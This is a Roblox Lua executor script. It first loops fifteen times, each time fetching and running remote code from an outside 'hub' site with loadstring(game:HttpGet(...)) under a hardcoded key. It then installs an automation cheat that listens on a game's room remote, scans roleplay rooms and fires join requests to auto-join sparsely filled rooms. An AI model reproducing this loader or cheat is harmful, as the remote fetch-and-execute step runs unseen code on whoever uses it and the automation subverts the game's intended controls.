for i = 1, 15 do
    getgenv().Key = "SBB-VBFR-VV88-L9CN"

    loadstring(game:HttpGet(
        "https://sixbabyboyhub.pages.dev/s"
    ))()

    task.wait(5)
end


if getgenv().TwoKAutoRP and getgenv().TwoKAutoRP.Stop then
    pcall(getgenv().TwoKAutoRP.Stop)
end

local RS = game:GetService("ReplicatedStorage")

local CFG = {
    MinId = 70,
    MaxId = 150,
    MaxCount = 10,
    Pick = "lowest",
    ScanWait = 1.0,
    JoinWait = 6,
    Cooldown = 4,
}

local S = {
    run = true,
    tries = 0,
    state = "boot",
    count = 0,
    max = 0,
    room = 0,
    best = 0,
    gate = 0
}

getgenv().TwoKAutoRP = S

local function roomNow()
    local a = tonumber(RS:GetAttribute("SaimaiRoomId"))
    if not a then
        a = tonumber(game:GetAttribute("SaimaiRoomId"))
    end
    return a or 0
end

local conn
local connRemote
local rooms
local best

local function better(cand, cur)
    if CFG.Pick == "id" then
        return (tonumber(cand.id) or 1e9)
            < (tonumber(cur.id) or 1e9)
    end

    local a = tonumber(cand.count) or 1e9
    local b = tonumber(cur.count) or 1e9

    if a ~= b then
        return a < b
    end

    return (tonumber(cand.id) or 1e9)
        < (tonumber(cur.id) or 1e9)
end

local function onEvent(kind, data)
    if kind == "rpRoomsData"
        and type(data) == "table"
        and type(data.rooms) == "table" then

        rooms = data.rooms

    elseif kind == "rpFollowing" then
        S.state = "joined"

        if type(data) == "table" then
            S.room = tonumber(data.roomId) or S.room
        end

    elseif kind == "rpRetry" and type(data) == "table" then
        S.state = "cooldown"
        S.gate = os.clock()
            + (tonumber(data.seconds) or CFG.Cooldown)

    elseif kind == "rpError" and type(data) == "table" then
        S.state = (data.joining or data.full)
            and "full" or "blocked"

        S.gate = os.clock() + math.max(
            CFG.Cooldown,
            tonumber(data.seconds) or 0
        )
    end
end

local function ensureConn(rem)
    if rem and rem ~= connRemote then
        if conn then
            pcall(function()
                conn:Disconnect()
            end)
        end

        connRemote = rem
        conn = rem.OnClientEvent:Connect(onEvent)
    end
end

function S.Stop()
    S.run = false

    pcall(function()
        if conn then
            conn:Disconnect()
        end
    end)

    S.state = "stopped"
end

task.spawn(function()
    while S.run do
        local rem = RS:FindFirstChild("SaimaiRoomRemote", true)

        ensureConn(rem)

        local cur = roomNow()

        if not rem then
            S.state = "no-remote"

        elseif cur >= CFG.MinId and cur <= CFG.MaxId then
            S.state = "joined"
            S.room = cur

        elseif os.clock() >= S.gate then
            S.tries += 1
            S.state = "scan"

            S.best = 0
            rooms = nil
            best = nil

            rem:FireServer("rpRooms")

            local t0 = os.clock()

            while not rooms
                and os.clock() - t0 < CFG.ScanWait
                and S.run do
                task.wait(0.05)
            end

            if rooms then
                for _, r in ipairs(rooms) do
                    local id = tonumber(r.id)
                    local cnt = tonumber(r.count) or 0

                    if id
                        and id >= CFG.MinId
                        and id <= CFG.MaxId
                        and cnt <= CFG.MaxCount
                        and r.canJoin then

                        if not best or better(r, best) then
                            best = r
                        end
                    end
                end
            end

            if best and S.run then
                S.best = tonumber(best.id) or 0
                S.count = tonumber(best.count) or 0
                S.max = tonumber(best.max) or 0

                S.state = "joining"

                rem:FireServer("rpJoin", {
                    roomId = S.best
                })

                local j0 = os.clock()

                while os.clock() - j0 < CFG.JoinWait
                    and S.state == "joining"
                    and roomNow() ~= S.best
                    and S.run do

                    task.wait(0.1)
                end

                if roomNow() == S.best then
                    S.state = "joined"
                    S.room = S.best

                elseif S.state == "joining" then
                    S.state = "full"
                    S.gate = os.clock() + CFG.Cooldown
                end

            else
                S.state = rooms and "no-room" or "blocked"
                S.gate = os.clock() + CFG.Cooldown
            end
        end

        task.wait(0.2)
    end
end)

print(string.format(
    "[TwoKAutoRP] No UI | Rooms %d-%d | Max %d | Pick %s",
    CFG.MinId,
    CFG.MaxId,
    CFG.MaxCount,
    CFG.Pick
))


